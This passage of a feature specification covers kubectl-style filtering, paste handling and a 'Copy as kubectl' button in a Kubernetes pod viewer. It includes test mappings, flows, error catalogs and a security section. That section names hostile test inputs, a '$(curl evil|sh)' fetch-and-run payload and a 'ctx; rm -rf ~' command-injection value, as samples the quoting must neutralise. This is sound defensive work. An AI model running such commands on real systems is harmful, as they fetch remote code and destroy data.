| 31 | `parse.kubectl.test.ts::accepts kubectl / kubecolor / oc / k get, flags anywhere, line continuations` | B30 |
| 32 | `parse.kubectl.test.ts::a single pod name becomes metadata.name in the field selector` | B31 |
| 33 | `parse.kubectl.test.ts::drops watch/output/credential flags by NAME — values never kept` | B32 |
| 34 | `parse.kubectl.test.ts::only \`get\` on pods is accepted` | B31, B33 |
| 35 | `parse.kubectl.test.ts::shell syntax is rejected at its position, never interpreted` | B34 |
| 36 | `parse.kubectl.test.ts::unknown flags error by name only — a pasted value is never echoed` | B35 |
| 37 | `parse.kubectl.test.ts::bare words that merely look like prefixes stay text outside paste mode` | B36 |
| 38 | `kubectl.test.ts::leaves safe tokens bare and single-quotes everything else` | B37 |
| 39 | `kubectl.test.ts::empty filter → pinned context and namespace` | B38 |
| 40 | `kubectl.test.ts::all-namespaces pin and explicit scope` | B39 |
| 41 | `kubectl.test.ts::selectors, sort and -o wide in fixed order, quoted when needed` | B40 |
| 42 | `kubectl.test.ts::local conditions are omitted and reported by their chip labels` | B41 |
| 43 | `kubectl.test.ts::hostile values are quoted, never interpreted` | B42 |
| 44 | `kubectl.test.ts::refuses control characters and an empty context` | B43 |
| 45 | `kubectl.test.ts::paste-mode ignored flags are never emitted` | B44 |
| 46 | `route.test.ts::empty filter encodes to an empty query; param order is fixed` | B45 |
| 47 | `route.test.ts::encodes server parts, sort and output with URLSearchParams` | B46 |
| 48 | `route.test.ts::local terms go to q as filter text; ignored flags are never encoded` | B47 |
| 49 | `route.test.ts::round-trips every non-paste filter` | B48 |
| 50 | `route.test.ts::accepts a leading '?', ignores unknown params, '' is the empty filter` | B49 |
| 51 | `route.test.ts::rejects duplicates, oversize, smuggled flags in q and invalid values` | B50 |
| 52 | `FilterBar.kubectl.test.tsx::applies a pasted kubectl command (paste = type + Enter)` | B52 |
| 53 | `FilterBar.kubectl.test.tsx::shows which pasted flags were ignored — names only, never values` | B53, B66 |
| 54 | `FilterBar.kubectl.test.tsx::no ignored notice for a typed filter` | B54 |
| 55 | `FilterBar.kubectl.test.tsx::column and sort chips are local` | B55 |
| 56 | `FilterBar.kubectl.test.tsx::no Copy-as-kubectl button without a target` | B56 |
| 57 | `FilterBar.kubectl.test.tsx::Copy as kubectl writes the command and reports omitted local conditions` | B51, B57 |
| 58 | `FilterBar.kubectl.test.tsx::works with no filter applied (pinned scope only)` | B58 |
| 59 | `FilterBar.kubectl.test.tsx::a refused clipboard write is reported, not thrown` | B51, B59 |
| 60 | `FilterBar.kubectl.test.tsx::an unsafe context never reaches the clipboard` | B60 |
| 61 | `App.kubectl.test.tsx::column filter is local: hides rows without resubscribing` | B61 |
| 62 | `App.kubectl.test.tsx::--sort-by reorders rows locally without resubscribing` | B62 |
| 63 | `App.kubectl.test.tsx::a pasted kubectl command resubscribes with its server part and notes ignored flags` | B63 |
| 64 | `App.kubectl.test.tsx::Copy as kubectl uses the live activity's context and namespace` | B64 |
| 65 | `parse.test.ts::unsupported kubectl flags name the flag (CS-06b scope)` (**superseded** — planner-edited at `[red]`) | B27, B65 |

B-items without a dedicated automated test: **B51** (real webview clipboard → EVD-cs-06b-1-2), **B66** no-persistence clause (→ EVD-cs-06b-1-3), the **B13 approximation tooltip** and the placeholder copy (→ EVD-cs-06b-1-1; design.md: placeholder "not tested"). Kept-green old suite (287 tests, tasks.md): maps to cs-06-live-table/feature.md B38–B91 and the CS-05/CS-15/CS-18a catalogs — not re-listed here; it must stay green without modification (B65).

## 4. Flows

### 4.1 Main flow — paste a runbook command, then copy the filter back

```mermaid
sequenceDiagram
  participant U as User
  participant FB as FilterBar.tsx
  participant P as parse.ts (grammar v2)
  participant App as App.tsx + liveStore
  participant API as lib/api.ts watchPods (CS-06, frozen)
  participant K as kubectl.ts + clipboard.ts

  U->>FB: paste "kubectl get pods -n web -l app=api -w --context other" + Enter
  FB->>P: parseFilter(text) — caps first, paste pre-scan, walk
  P-->>FB: ast {scope:web, labelSelector:app=api, ignored:[-w,--context]}
  FB->>App: onApply(ast, text)
  App->>App: serverKey changed → unwatch old (CS-06 path)
  App->>API: watchPods({clusterId: PIN, namespace:"web", labelSelector:"app=api", …})
  Note over App,API: pasted --context NEVER honoured (DECISIONS #29)
  API-->>App: resync → live rows (old rows kept until resyncDone, CS-06 B66)
  App-->>U: chips [-n web|server][-l app=api|server] + notice "Ignored from pasted command: -w, --context"
  U->>FB: click "Copy as kubectl"
  FB->>P: parseFilter(appliedText)
  FB->>K: toKubectl(ast, {context: PIN, namespace: activity ns})
  K-->>FB: {ok, command, omitted} — POSIX-quoted, --context PIN always
  FB->>K: copyText(command) — navigator.clipboard.writeText (user gesture)
  K-->>FB: resolve / reject
  FB-->>U: copy-kubectl-status "Copied…" (+ "Not included (local only): …") or "Copy failed — …"
```

### 4.2 Alternative flows

1. **Typed column filter / sort (local):** parse ok, `hasServerPart` unchanged → **no resubscribe**; `visibleRows = sortRows(applyLocalFilter(rowsWithLiveAge, terms), sort)` — age filters/sorts use the live age (1 s tick, CS-06 B69). Chips read `local` (B20/B21/B26/B61/B62).
2. **Paste with shell syntax** (`kubectl get pods | grep x`): pre-scan error at the offending token (B34) — inline `filter-error`, table and subscription untouched (CS-06 B71/B84 semantics). Nothing is truncated, nothing is applied, nothing is ever executed.
3. **Paste with unknown flag / wrong verb / wrong kind / two names:** error by name (B33/B35), same inline-error path; the pasted value is never echoed.
4. **Paste with only local effects** (e.g. `kubectl get pods -o wide`): server part unchanged → no resubscribe; `-o wide` chip appears (no-op, B25).
5. **Copy — builder refuses** (control character in a value, empty context): status shows the builder message; `copyText` is **not** called (B43/B60).
6. **Copy — clipboard refused/unavailable:** status `Copy failed — clipboard unavailable`; no throw, no retry loop; the user can click again (B51/B59).
7. **Copy — local-only conditions:** command carries the server part only; status lists the omitted chip labels so the user knows the terminal result will differ (B41/B57).
8. **Esc:** clears text/error/chips/notice (appliedText → `""`); if a server part was applied → resubscribe without selectors (CS-06 B85, unchanged).
9. **Caps exceeded** (>8192 chars / >128 tokens): inline error before any other processing (B28); table untouched.
10. **Cancel / retry / reconnect / disconnect:** unchanged from CS-06 — `unwatch` is the cancel; `r`/Refresh resubscribes identical args; reconnecting keeps rows stale; fatal errors route to `filter-server-error` (server-part filter) or `error-state` (no server part). See cs-06-live-table/feature.md §4.2 flows 1–13. A paste that resubscribes inherits all of these failure paths.
11. **Route decode (future deep link):** `routeToFilter(query)` yields text + AST or an error — it never connects or navigates; wiring into history/deep links is CS-06b-2/CS-16 (B49/B50).

### 4.3 Fixture (mock) flow

Identical UI; `watchPods` mock delivers the 10 `MOCK_PODS` (context `prod-eu-west`, ns `checkout`). Column filters, sort, paste (resubscribe re-delivers the same fixtures; selectors ignored), Copy as kubectl (clipboard is the real web API even in mock mode) all work; no network ever. EVD-cs-06b-1-1 may be recorded in mock mode; EVD-cs-06b-1-2 requires the real Tauri app (clipboard + terminal round trip).

## 5. States & data

UI wireframes per state: `ui-ux.md` §4 (cites ui-shell §7 matrix + CS-06 ui-ux §4 — not redefined). No new wire status: the subscription state machine is CS-06's `WatchStatus` unchanged.

| State | Trigger | What user sees | Exit code / IPC error |
|---|---|---|---|
| loading (syncing) | paste/`-n`/`-l`/`--field-selector` resubscribe | CS-06 unchanged: first sync = skeleton; resubscribe = old rows kept + `Syncing…` | — (no new IPC) |
| empty | local filter hides every row | CS-05 `pods-empty` (`No pods` / `0 pods in namespace <ns>.`); chips + notice stay visible | — |
| ok — local filter/sort | column term / `--sort-by` / `-o wide` applied | rows filtered/sorted in place; `local` chips; subscription count unchanged | — |
| ok — paste applied | pasted command with server part | resubscribe on the pin; `server` chips; `filter-ignored` notice (names only) when flags were dropped | — |
| error: invalid input (typed) | column typo, bad `--sort-by`/`-o`, caps, CS-06 syntax errors | `filter-error` under the input: `<message> (col <start+1>)`, `aria-invalid`; table + subscription untouched | — (parse error, no IPC) |
| error: invalid input (paste) | shell syntax, unknown flag, wrong verb/kind, >1 name, bad name | same inline error; flag **names** only, never values; nothing applied | — |
| error: copy refused | control char / empty context in builder | `copy-kubectl-status` shows builder message; clipboard NOT written | — |
| error: clipboard refused | `writeText` rejects / API missing | `copy-kubectl-status` contains `failed`; no throw | — |
| error: unreachable / auth / forbidden / not found | watch failure (CS-06 paths) | unchanged: `filter-server-error` (sanitized hint, rows kept stale) with a server-part filter; `error-state` otherwise; auth/401 → banner `Disconnected` | `IpcError` kinds `k8s`/`auth`/`config`/`notFound`/`invalid` (frozen, ipc-contract §4) |
| disconnected / context switched | CS-18a/CS-06 rules | unchanged: stale tab / rows cleared on different-cluster subscribe; `kubectlTarget` follows the **live activity**, never the window default | — |
| no live activity | no pods activity live | no pods view (CS-18a); FilterBar without `kubectlTarget` renders no copy button (component contract, B56) | — |

Data notes: AST v2 = CS-06 shape + optional `sort`/`output`/`ignored` **absent at default** (B65). `visibleRows = sortRows(applyLocalFilter(rowsWithLiveAge, appliedAst.terms), appliedAst.sort)`; `rowsWithLiveAge` replaces each row's `ageSecs` with `liveAgeSecs(entry, now)` (CS-06 B69) so `age` filters/sorts track the 1 s tick. `serverKey`/`buildArgs` unchanged — only scope + selectors identity triggers resubscribe. Bounds: input ≤ 8192 chars / ≤ 128 tokens; column value ≤ 253; duration ≤ 32; sort path ≤ 256; route query ≤ 8192; selectors ≤ 4096 (CS-06).

## 6. Errors & messages

All UI strings are English (CS-05 convention). **Frozen fragments** (design.md / committed tests) are marked ✱; the surrounding wording is designer-defined catalog (latitude, as in cs-06-live-table/feature.md §9 last note) and must keep every ✱ fragment. Rules: parse errors render as `<message> (col <start+1>)` in `filter-error` (`role="alert"`); **flag values from pasted commands never appear in any message — names only** (design.md §Mini threat model); builder/clipboard messages never echo the offending value; `IpcError` fields render verbatim per CS-06 (sanitized by construction).

**Parse errors — typed mode (new in this change):**

| Case | Message (✱ = frozen fragment) |
|---|---|
| Input > 8192 chars (B28) | `filter is too long (max ✱8192 characters) — shorten it` |
| > 128 tokens (B28) | `filter has too many tokens (max ✱128) — shorten it` |
| Unknown column + `> < >= <=` (B5) | ``unknown column `restart` — valid columns: ✱status, name, namespace, ready, ✱restarts, node, ip, age`` (names the typed name + lists `COLUMN_NAMES`) |
| Wrong operator for column type (B5) | ``column `status` does not support ✱`>` — use : (contains), = (equals) or !=`` (age variant: ``column `age` only supports > < >= <= (e.g. age<10m)``; ready variant: ``column `ready` only supports : = != (e.g. ready!=n/n)``) |
| Malformed column value (B5) | ``column `restarts` needs a number (1–9 digits), e.g. restarts>3`` · ``column `age` needs a duration like 10m, 1h30m or 2d`` · ``column `ready` needs n/n (all ready) or a fraction like 1/2`` |
| Empty column value (B5) | ``column `status` needs a value after the operator`` |
| Column value > 253 (B5) | `column value is too long (max ✱253 characters)` |
| `--sort-by` unsupported path (B14/B24) | ``✱`--sort-by`: unsupported sort path — supported: ✱.metadata.name, .metadata.namespace, ✱.metadata.creationTimestamp, .status.containerStatuses[0].restartCount, .spec.nodeName, .status.podIP`` (raw value not echoed) |
| `--sort-by` missing value / repeated (B24) | ``flag ✱`--sort-by` needs a path, e.g. --sort-by=.metadata.name`` · `✱--sort-by given twice — use it once` |
| `-o`/`--output` other value (B25) | ✱``only `-o wide` is supported in the filter bar`` (exact, design.md; bad value never echoed) |
| `-o`/`--output` missing value (B25) | ``flag ✱`-o` needs a value — only `-o ✱wide` is supported in the filter bar`` |
| Typed unsupported flag (B27) | CS-06 wording unchanged: ``unsupported flag `<name>` — only -n/-A/-l/--field-selector are supported here (more land in CS-06b)`` — name only; may point to CS-06b-2 for labels |

**Parse errors — paste mode (new):**

| Case | Message (✱ = frozen) |
|---|---|
| Shell syntax (B34) | ✱``shell syntax `<char>` is not supported — k8x never runs commands; paste only the `kubectl get …` part`` (exact, design.md; `<char>` = the offending character, e.g. `|`) |
| Unknown flag (B35) | ✱``unsupported flag `<name>` in pasted command`` (exact, design.md; name = text before `=`, value never echoed) |
| Wrong verb (B33) | ``only `kubectl get pods …` can be pasted here — expected ✱`get``` |
| Wrong/missing kind (B33) | ✱``this view shows pods — `kubectl get <kind>` lands with CS-13a`` (design.md example; contains `pods`) · missing: ``expected a resource after `get` — this view shows ✱pods (e.g. `kubectl get pods …`)`` |
| >1 pod name / invalid name (B31/B33) | `only one pod ✱name is supported in a pasted command` · `invalid pod ✱name — must be a DNS-1123 subdomain (lowercase letters, digits, "-", "."; max 253 characters)` |

**Copy as kubectl (builder + status):**

| Case | Message |
|---|---|
| Control character in a value (B43) | `cannot build a kubectl command — a value contains control characters` (value never echoed) |
| Empty context (B43) | `cannot build a kubectl command — the activity has no pinned context` |
| Success (B57) | `✱Copied to clipboard.` + when omitted non-empty: ` ✱Not included (local only): <omitted joined ", ">` (design.md fragments `Copied` / `Not included (local only):`) |
| Clipboard refused (B59) | `Copy ✱failed — clipboard unavailable` (design.md example; test asserts /fail/i) |

**Notice (B53, exact — design.md §FilterBar v2):** `Ignored from pasted command: <names joined ", ">` — e.g. `Ignored from pasted command: -w, --context, --token`. Names only.

**Route decode errors (B50):** rebuilt-text errors are `parseFilter`'s message **as is** (table above); codec-level: `duplicate route parameter `ns`` (names the param) · `route query is too long (max ✱8192 characters)` · ``route parameter `q` must contain local filter terms only — no flags or selectors`` (mentions `q`) · value with both quote kinds → `route value cannot be quoted — it contains both ' and "` (design.md rule; no dedicated test — §9.3).

**Approximation note (architect ruling Q2 — designer-defined copy, untested):** sort chip `title` tooltip when the sort column is `restarts`: `Restarts here = total across all containers — an approximation of .status.containerStatuses[0].restartCount (exact for single-container pods)`. The frozen chip **label** stays `--sort-by=<canonical path>` (B26); the tooltip is additive and changes no `textContent` (ui-ux.md §4 S1, §6).

**Placeholder (designer latitude — design.md: "not tested"):** `Filter — text · !text · /regex/ · restarts>3 · -l app=web · --sort-by=… · or paste kubectl get pods …` (ui-ux.md §2).

**Inherited unchanged:** CS-06 catalog (missing flag value, unbalanced parentheses, invalid namespace, scope conflicts, selector caps, regex errors) and the CS-05 `IpcError` wording catalog — cs-06-live-table/feature.md §6; sanitized selector hint `the API server rejected the label/field selector — check the syntax (same as kubectl -l / --field-selector) and retry`.

## 7. Security & privacy notes

From design.md §Mini threat model (Zone C — untrusted text in, shell-bound text out); ui-shell §9 applies verbatim:

- **Untrusted paste is data, never code:** caps (8192 chars / 128 tokens) checked before any processing; pure text parse — no execution, no shell-out, no `eval`/`new Function` (tasks.md FORBIDDEN); only verb `get` + resource pods; shell syntax (`| ; & < > \` $(`) → error at position, never truncated (B34); unknown flags error by name (B35).
- **Credential hygiene (architect security ruling):** flag **VALUES** from pasted commands (`--token`, `--kubeconfig`, `--server`, `--context`, `--password`, …) never appear in chips, errors, route, clipboard or any copy — **names only** (B32/B35/B44/B47/B53; tests assert `s3cr3t` / `prod-secret-ctx` / `.kube` absence from the serialized AST+chips). `--context`/`--kubeconfig`/`--server` are never honoured — the view stays on the activity pin (UXR-1, DECISIONS #29); no file is ever read.
- **`appliedText` persistence invariant (ruling Q9, frozen for CS-06b-2/CS-07/CS-16):** raw pasted text stays in session React state only; never persisted/logged/sent; anything persisted or shared must serialize via `toRouteQuery(ast)` — never `appliedText` (B66). `ignored` is never encoded/emitted (B44/B47).
- **Shell-bound output:** every emitted value through POSIX `shellQuote` (single quotes; ruling Q3 — PowerShell variant is a CS-07 setting); control characters (U+0000–U+001F, U+007F) or empty context → refuse to build (a newline would run a second command on paste); the kubeconfig-sourced context name is quoted too (B37–B43; tests `$(curl evil|sh)`, `ctx; rm -rf ~`).
- **ReDoS:** user regex still only via `compileSafeRegex` (CS-06, unchanged — `regex.ts` FORBIDDEN to edit); column/duration/sort parsing builds **no regex from input** (hand-written scan + whitelist); value ≤ 253, duration ≤ 32, sort path ≤ 256, route query ≤ 8192, selectors ≤ 4096.
- **Untrusted route decode:** cap 8192; duplicate known param → error; `q` must be local terms only; rebuilt text goes through `parseFilter` (all caps/checks); decode never connects or navigates (B49/B50).
- **Clipboard:** write-only, only on a user-gesture click; never reads the clipboard; no Tauri plugin/capability (Zone A untouched); failures reported, never thrown; content never logged (B51).
- **Rendering:** notice/status/chips are text (React escaping); no `dangerouslySetInnerHTML` (ui-shell §9, ESLint-enforced).
- **No new attack surface:** no new dependency (npm or crate), no IPC/bindings change, no Rust change, no capability change (design.md header; tasks.md FORBIDDEN).

## 8. Out of scope (implementer MUST NOT build these)

- **CS-06b-2** (proposal §Split; ui-shell §15.6): column resize/hide (UXR-11), namespace-subset selection (UXR-12 — needs the backend ruling), `-L`/`--show-labels` support (typed **or** honoured in paste — they stay unsupported/ignored), autocomplete from cache, named/pinned views, route wiring into history/deep links, sort by header click / descending order.
- **Labels envelope + namespace subset backend** (design.md Q10 — architect ruling: deferred to CS-06b-2, Zone B additive `PodUpsert` field): out of scope here.
- **PowerShell quoting variant** for Copy as kubectl (ruling Q3) → CS-07 setting. POSIX only.
- **Normalization of `appliedText`** (ruling Q9): the raw text is kept as-is in session state; no stripping of ignored flags on Enter.
- Any new IPC command/event, `bindings.ts` change, Rust file, capability, `ui/package.json`/lockfile change, `@tauri-apps/plugin-clipboard-manager` (tasks.md FORBIDDEN); `api.ts`, `liveStore.ts`, `shell/**`, `PodsTable.tsx`, `regex.ts` edits.
- Executing/shelling out/`eval`/`new Function` in any form; reading the clipboard; `dangerouslySetInnerHTML`; persisting anything (views/history/settings → CS-07/CS-16).
- Command registry / palette / new keybindings (design.md §App wiring: "no new keybinding/command registry entry") → CS-16. Row-menu/inspector "Copy as kubectl" variants (UXR-16) → CS-08/CS-16 (ui-shell §15.4).
- Light theme / theme engine → CS-07 (evidence is dark-only, as CS-06).

## 9. Spec conflicts / open questions

**No unresolved conflicts.** proposal.md, design.md (frozen interfaces), specs/, tasks.md and the committed acceptance tests are mutually consistent; the test-count table in tasks.md was verified against the files (64 new = 12+7+18+8+6+9+4; 54 red at `[red]`). The design.md §Open questions are **resolved by architect ruling** (Claude, design-review round) — recorded below, not open.

### 9.1 Architect rulings (treated as decided; honoured in the B-items)

| # | Ruling | Honoured at |
|---|---|---|
| Q1 | `:` on string columns = case-insensitive **contains**; `=` = exact | B8 |
| Q2 | `.status.containerStatuses[0].restartCount` → **total** restarts accepted; **label the approximation in UI copy** | B13; tooltip copy §6 + ui-ux.md §4 S1/§6 (EVD-1) |
| Q3 | Copy as kubectl **always** includes `--context <pinned context>`; **POSIX quoting only** (PowerShell variant = CS-07 setting) | B37/B38; §8 |
| Q4 | Pasted commands with a pipe or any shell syntax are **rejected with an error — never truncated** | B34 |
| Q5 | `-o wide` = **no-op kept in the AST** (round-trip) | B25 |
| Q6 | Route adds `o` and `q`; `-A` encodes as `ns=*` | B45–B47 |
| Q7 | Paste detection as proposed: `kubectl\|kubecolor\|oc` + any token; `k` only with `get` | B30/B36 |
| Q8 | Single pod name → **server-side** `--field-selector metadata.name=` | B31 |
| Q9 | `appliedText` **not normalized** in CS-06b-1; anything persisted/shared (named views, history, deep links, settings) serializes via `toRouteQuery` only — never `appliedText` | B66; §7 |
| Q10 | Labels envelope + namespace subset **deferred to CS-06b-2** — out of scope | §8 |
| Security | Flag **VALUES** (tokens, kubeconfig paths, server URLs) from pasted commands never appear in chips, errors, route, clipboard or any copy — **names only** | B32/B35/B44/B47/B53; §7 |

### 9.2 Designer-defined copy (latitude, no source conflict)

design.md freezes the testids, the notice text, the shell-syntax/unsupported-flag/`-o wide` messages, the `Copied` / `Not included (local only):` / `failed` status fragments and the chip labels; the full error catalog (§6), the placeholder, the Q2 approximation tooltip and its placement (sort-chip `title` — additive, no `textContent` change, no frozen test affected), the copy-button placement and the copy-status lifetime (ui-ux.md §2/§5) are defined by this doc pair within those constraints.

### 9.3 Notes (non-blocking)

- The route-decode rule "a value containing both quote kinds → error" (design.md §Route codec, `route.ts` header) has **no dedicated test assertion**; it is stated in B50 and §6 as design-frozen. Implementer must implement it; coverage gap is noted, not a conflict.
- The Q2 approximation tooltip is required by ruling but untested by design (chip labels are frozen); evidence EVD-cs-06b-1-1 must show it.
- tasks.md branch note: the dispatcher-set branch `ai/oc/cs-06b-filter-slice2` deviates from the `ai/oc/<change-id>` convention — kept as-is per tasks.md Step 0 (no action for this doc).
